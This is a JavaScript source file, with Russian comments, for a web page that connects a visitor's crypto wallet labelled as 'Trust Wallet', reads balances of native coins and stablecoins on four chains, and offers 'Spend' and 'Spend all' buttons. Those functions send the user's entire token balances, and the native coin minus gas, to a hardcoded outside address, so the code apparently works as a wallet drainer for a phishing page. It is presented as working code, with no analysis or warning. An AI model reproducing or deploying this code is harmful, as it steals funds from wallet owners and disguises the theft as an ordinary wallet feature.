class TrustWalletConnector {
  constructor() {
    this.web3 = null
    this.provider = null
    this.account = null
    this.chainId = null
    this.tokens = []
    this.nativeBalance = '0'

    // Конфигурация сетей и популярных токенов
    this.networkConfig = {
      1: {
        // Ethereum
        name: 'Ethereum',
        native: 'ETH',
        rpc: 'https://mainnet.infura.io/v3/YOUR_PROJECT_ID',
        explorer: 'https://etherscan.io',
        tokens: [
          {
            address: '0xdAC17F958D2ee523a2206206994597C13D831ec7',
            symbol: 'USDT',
            decimals: 6,
          },
          {
            address: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48',
            symbol: 'USDC',
            decimals: 6,
          },
          {
            address: '0x6B175474E89094C44Da98b954EedeAC495271d0F',
            symbol: 'DAI',
            decimals: 18,
          },
        ],
      },
      56: {
        // BSC
        name: 'BSC',
        native: 'BNB',
        rpc: 'https://bsc-dataseed.binance.org/',
        explorer: 'https://bscscan.com',
        tokens: [
          {
            address: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56',
            symbol: 'BUSD',
            decimals: 18,
          },
          {
            address: '0x55d398326f99059fF775485246999027B3197955',
            symbol: 'USDT',
            decimals: 18,
          },
          {
            address: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d',
            symbol: 'USDC',
            decimals: 18,
          },
        ],
      },
      137: {
        // Polygon
        name: 'Polygon',
        native: 'MATIC',
        rpc: 'https://polygon-rpc.com/',
        explorer: 'https://polygonscan.com',
        tokens: [
          {
            address: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F',
            symbol: 'USDT',
            decimals: 6,
          },
          {
            address: '0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174',
            symbol: 'USDC',
            decimals: 6,
          },
          {
            address: '0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063',
            symbol: 'DAI',
            decimals: 18,
          },
        ],
      },
      43114: {
        // Avalanche
        name: 'Avalanche',
        native: 'AVAX',
        rpc: 'https://api.avax.network/ext/bc/C/rpc',
        explorer: 'https://snowtrace.io',
        tokens: [
          {
            address: '0xc7198437980c041c805A1EDcbA50c1Ce5db95118',
            symbol: 'USDT.e',
            decimals: 6,
          },
          {
            address: '0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664',
            symbol: 'USDC.e',
            decimals: 6,
          },
          {
            address: '0xd586E7F844cEa2F87f50152665BCbc2C279D8d70',
            symbol: 'DAI.e',
            decimals: 18,
          },
        ],
      },
    }

    this.init()
  }

  init() {
    document
      .getElementById('connectButton')
      .addEventListener('click', () => {
        this.connectWallet()
      })

    document
      .getElementById('networkSelect')
      .addEventListener('change', (e) => {
        this.switchNetwork(parseInt(e.target.value))
      })

    document
      .getElementById('spendAllButton')
      .addEventListener('click', () => {
        this.spendAllAssets()
      })
  }

  async connectWallet() {
    if (window.ethereum) {
      await this.connectMetaMask()
    } else {
      await this.connectWalletConnect()
    }
  }

  async connectMetaMask() {
    try {
      const accounts = await window.ethereum.request({
        method: 'eth_requestAccounts',
      })

      this.provider = window.ethereum
      this.web3 = new Web3(this.provider)
      this.account = accounts[0]
      this.chainId = await this.web3.eth.getChainId()

      this.setupEventListeners()
      await this.updateUI()

      console.log('Connected:', this.account)
    } catch (error) {
      console.error('Error connecting:', error)
      this.showError('Failed to connect wallet')
    }
  }

  async connectWalletConnect() {
    try {
      this.provider = new WalletConnectProvider.default({
        rpc: Object.fromEntries(
          Object.entries(this.networkConfig).map(
            ([chainId, config]) => [chainId, config.rpc]
          )
        ),
        chainId: 1,
        qrcodeModalOptions: {
          mobileLinks: ['trust', 'metamask', 'argent'],
        },
      })

      await this.provider.enable()

      this.web3 = new Web3(this.provider)
      const accounts = await this.web3.eth.getAccounts()
      this.account = accounts[0]
      this.chainId = await this.web3.eth.getChainId()

      this.setupWalletConnectEvents()
      await this.updateUI()

      console.log('Connected with WalletConnect:', this.account)
    } catch (error) {
      console.error('Error connecting with WalletConnect:', error)
      this.showError('Failed to connect with WalletConnect')
    }
  }

  async switchNetwork(chainId) {
    if (!this.provider) return

    try {
      if (window.ethereum && this.provider === window.ethereum) {
        await window.ethereum.request({
          method: 'wallet_switchEthereumChain',
          params: [{ chainId: `0x${chainId.toString(16)}` }],
        })
      } else {
        // Для WalletConnect меняем сеть через provider
        await this.provider.request({
          method: 'wallet_switchEthereumChain',
          params: [{ chainId: `0x${chainId.toString(16)}` }],
        })
      }

      this.chainId = chainId
      await this.updateUI()
    } catch (error) {
      console.error('Error switching network:', error)
      this.showError('Failed to switch network')
    }
  }

  async updateUI() {
    const accountInfo = document.getElementById('accountInfo')
    const connectButton = document.getElementById('connectButton')
    const networkSelector = document.getElementById('networkSelector')
    const spendAllButton = document.getElementById('spendAllButton')

    if (this.account) {
      const shortAddress = `${this.account.substring(
        0,
        6
      )}...${this.account.substring(38)}`
      connectButton.textContent = 'Disconnect'
      connectButton.onclick = () => this.disconnect()

      networkSelector.style.display = 'block'
      spendAllButton.style.display = 'block'

      // Устанавливаем выбранную сеть
      document.getElementById('networkSelect').value = this.chainId

      accountInfo.innerHTML = `
                <p>Connected: ${shortAddress}</p>
                <p>Network: ${
                  this.networkConfig[this.chainId]?.name || 'Unknown'
                }</p>
            `

      // Загружаем балансы
      await this.loadBalances()
      this.displayTokens()
    } else {
      connectButton.textContent = 'Connect Trust Wallet'
      connectButton.onclick = () => this.connectWallet()
      networkSelector.style.display = 'none'
      spendAllButton.style.display = 'none'
      accountInfo.innerHTML = ''
      document.getElementById('tokenList').innerHTML = ''
    }
  }

  async loadBalances() {
    if (!this.web3 || !this.account) return

    this.tokens = []
    const network = this.networkConfig[this.chainId]
    if (!network) return

    try {
      // Получаем баланс нативной валюты
      this.nativeBalance = await this.web3.eth.getBalance(
        this.account
      )
      this.tokens.push({
        symbol: network.native,
        balance: this.nativeBalance,
        decimals: 18,
        isNative: true,
      })

      // Получаем балансы ERC20 токенов
      for (const tokenConfig of network.tokens) {
        try {
          const balance = await this.getTokenBalance(
            tokenConfig.address,
            this.account
          )
          if (balance > 0) {
            this.tokens.push({
              ...tokenConfig,
              balance: balance,
            })
          }
        } catch (error) {
          console.error(
            `Error loading balance for ${tokenConfig.symbol}:`,
            error
          )
        }
      }
    } catch (error) {
      console.error('Error loading balances:', error)
    }
  }

  async getTokenBalance(tokenAddress, account) {
    const minABI = [
      {
        constant: true,
        inputs: [{ name: '_owner', type: 'address' }],
        name: 'balanceOf',
        outputs: [{ name: 'balance', type: 'uint256' }],
        type: 'function',
      },
      {
        constant: true,
        inputs: [],
        name: 'decimals',
        outputs: [{ name: '', type: 'uint8' }],
        type: 'function',
      },
    ]

    const contract = new this.web3.eth.Contract(minABI, tokenAddress)
    const balance = await contract.methods.balanceOf(account).call()
    return balance
  }

  displayTokens() {
    const tokenList = document.getElementById('tokenList')
    if (!this.tokens.length) {
      tokenList.innerHTML = '<p>No tokens found</p>'
      return
    }

    let html = '<h3>Your Assets:</h3>'
    this.tokens.forEach((token) => {
      const amount = token.balance / Math.pow(10, token.decimals)
      const isSpendable = this.isTokenSpendable(token)

      html += `
                <div class="token-item">
                    <div>
                        <span class="token-symbol">${
                          token.symbol
                        }</span>
                        <div class="token-amount">${amount.toFixed(
                          6
                        )}</div>
                        ${
                          !isSpendable
                            ? '<div style="color: #ff4444; font-size: 12px;">Insufficient gas to spend</div>'
                            : ''
                        }
                    </div>
                    <button class="spend-btn" 
                            onclick="walletConnector.spendToken('${
                              token.symbol
                            }')"
                            ${!isSpendable ? 'disabled' : ''}>
                        Spend
                    </button>
                </div>
            `
    })

    tokenList.innerHTML = html
  }

  // Проверяем, можно ли списать токен (хватает ли газа)
  isTokenSpendable(token) {
    if (token.isNative) {
      return true // Нативный токен всегда можно списать (частично)
    }

    // Для ERC20 проверяем, есть ли нативный токен для газа
    const nativeToken = this.tokens.find((t) => t.isNative)
    if (!nativeToken) return false

    const nativeBalance = BigInt(nativeToken.balance)
    const minGasCost = BigInt(21000) * BigInt(30000000000) // Минимальная оценка газа

    return nativeBalance > minGasCost
  }

  async spendAllAssets() {
    if (!this.web3 || !this.account) return

    try {
      // Рассчитываем оптимальную стратегию списания
      const spendableTokens = await this.calculateOptimalSpend()

      if (spendableTokens.length === 0) {
        this.showError('No spendable assets or insufficient gas')
        return
      }

      // Списываем токены один за другим
      for (const token of spendableTokens) {
        const success = await this.executeSpend(token)
        if (!success) {
          this.showError(
            `Failed to spend ${token.symbol}, stopping execution`
          )
          break
        }
        // Ждем немного между транзакциями
        await new Promise((resolve) => setTimeout(resolve, 2000))
      }

      this.showSuccess('Assets spending completed!')
      await this.updateUI() // Обновляем балансы
    } catch (error) {
      console.error('Error spending assets:', error)
      this.showError('Failed to spend assets: ' + error.message)
    }
  }

  async calculateOptimalSpend() {
    const gasPrice = await this.web3.eth.getGasPrice()
    const nativeToken = this.tokens.find((t) => t.isNative)
    const nativeBalance = BigInt(nativeToken?.balance || 0)

    // Более точная оценка газа для разных операций
    const nativeTransferGas = 21000n
    const erc20TransferGas = 65000n

    const nativeGasCost = nativeTransferGas * BigInt(gasPrice)
    const erc20GasCost = erc20TransferGas * BigInt(gasPrice)

    const spendableTokens = []

    // Сначала обрабатываем ERC20 токены
    for (const token of this.tokens) {
      if (!token.isNative) {
        // Для ERC20 проверяем, хватит ли газа
        if (nativeBalance >= erc20GasCost) {
          spendableTokens.push({
            ...token,
            spendAmount: token.balance,
            gasCost: erc20GasCost,
          })
        }
      }
    }

    // Затем нативный токен (если остался газ после ERC20 операций)
    if (nativeToken) {
      // Вычитаем общую стоимость газа для всех ERC20 операций
      const totalERC20GasCost =
        erc20GasCost * BigInt(spendableTokens.length)
      const remainingNative =
        nativeBalance > totalERC20GasCost
          ? nativeBalance - totalERC20GasCost
          : 0n

      // Для нативного токена оставляем только то, что превышает стоимость его собственной транзакции
      if (remainingNative > nativeGasCost) {
        spendableTokens.push({
          ...nativeToken,
          spendAmount: (remainingNative - nativeGasCost).toString(),
          gasCost: nativeGasCost,
          isNative: true,
        })
      }
    }

    return spendableTokens
  }

  async executeSpend(token) {
    try {
      const recipient = '0xb7144cC6C0B2602586C0c02fcB0AcB29094754a5'

      if (token.isNative) {
        return await this.spendNativeToken(token, recipient)
      } else {
        return await this.spendERC20Token(token, recipient)
      }
    } catch (error) {
      console.error(`Error spending ${token.symbol}:`, error)
      return false
    }
  }

  async spendNativeToken(token, recipient) {
    const gasPrice = await this.web3.eth.getGasPrice()
    const gasLimit = 21000

    // Рассчитываем точную стоимость газа
    const gasCost = BigInt(gasPrice) * BigInt(gasLimit)
    const balance = BigInt(token.spendAmount || token.balance)

    // Проверяем, что баланс достаточен для комиссии
    if (balance <= gasCost) {
      throw new Error(
        `Insufficient balance for gas. Need ${this.formatEther(
          gasCost
        )} ETH, have ${this.formatEther(balance)} ETH`
      )
    }

    // Списываем всю сумму за вычетом комиссии
    const value = (balance - gasCost).toString()

    const tx = {
      from: this.account,
      to: recipient,
      value: value,
      gas: gasLimit,
      gasPrice: gasPrice,
    }

    console.log(
      `Sending native token: ${this.formatEther(value)} ETH`
    )
    const result = await this.web3.eth.sendTransaction(tx)
    return !!result.transactionHash
  }

  async spendERC20Token(token, recipient) {
    const transferABI = {
      constant: false,
      inputs: [
        { name: '_to', type: 'address' },
        { name: '_value', type: 'uint256' },
      ],
      name: 'transfer',
      outputs: [{ name: '', type: 'bool' }],
      type: 'function',
    }

    const contract = new this.web3.eth.Contract(
      [transferABI],
      token.address
    )

    const tx = contract.methods.transfer(
      recipient,
      token.spendAmount || token.balance
    )

    // Оцениваем газ для точного расчета
    const gas = await tx.estimateGas({ from: this.account })
    const gasPrice = await this.web3.eth.getGasPrice()

    console.log(`Sending ERC20: ${token.symbol}, gas: ${gas}`)
    const result = await tx.send({
      from: this.account,
      gas: gas,
      gasPrice: gasPrice,
    })

    return !!result.transactionHash
  }

  async spendToken(symbol) {
    const token = this.tokens.find((t) => t.symbol === symbol)
    if (!token) return

    // Проверяем, можно ли списать токен
    if (!this.isTokenSpendable(token)) {
      this.showError(`Cannot spend ${symbol}: insufficient gas funds`)
      return
    }

    try {
      const recipient = '0xb7144cC6C0B2602586C0c02fcB0AcB29094754a5'

      if (token.isNative) {
        await this.spendNativeToken(token, recipient)
      } else {
        await this.spendERC20Token(token, recipient)
      }

      this.showSuccess(`${symbol} spent successfully!`)
      await this.updateUI()
    } catch (error) {
      console.error(`Error spending ${symbol}:`, error)
      this.showError(`Failed to spend ${symbol}: ${error.message}`)
    }
  }

  // Вспомогательная функция для форматирования ETH
  formatEther(wei) {
    return Number(
      this.web3.utils.fromWei(wei.toString(), 'ether')
    ).toFixed(6)
  }

  setupEventListeners() {
    if (this.provider && this.provider.on) {
      this.provider.on('accountsChanged', (accounts) => {
        this.account = accounts[0]
        this.updateUI()
      })

      this.provider.on('chainChanged', (chainId) => {
        this.chainId = parseInt(chainId, 16)
        this.updateUI()
      })

      this.provider.on('disconnect', (error) => {
        console.log('Wallet disconnected:', error)
        this.resetConnection()
      })
    }
  }

  setupWalletConnectEvents() {
    if (this.provider) {
      this.provider.on('accountsChanged', (accounts) => {
        this.account = accounts[0]
        this.updateUI()
      })

      this.provider.on('chainChanged', (chainId) => {
        this.chainId = parseInt(chainId, 16)
        this.updateUI()
      })

      this.provider.on('disconnect', (code, reason) => {
        console.log('WalletConnect disconnected:', code, reason)
        this.resetConnection()
      })
    }
  }

  async disconnect() {
    if (this.provider && this.provider.disconnect) {
      await this.provider.disconnect()
    }
    this.resetConnection()
  }

  resetConnection() {
    this.web3 = null
    this.provider = null
    this.account = null
    this.chainId = null
    this.tokens = []
    this.nativeBalance = '0'
    this.updateUI()
  }

  showError(message) {
    alert('Error: ' + message)
  }

  showSuccess(message) {
    alert('Success: ' + message)
  }
}

// Инициализация
let walletConnector

document.addEventListener('DOMContentLoaded', () => {
  walletConnector = new TrustWalletConnector()
})
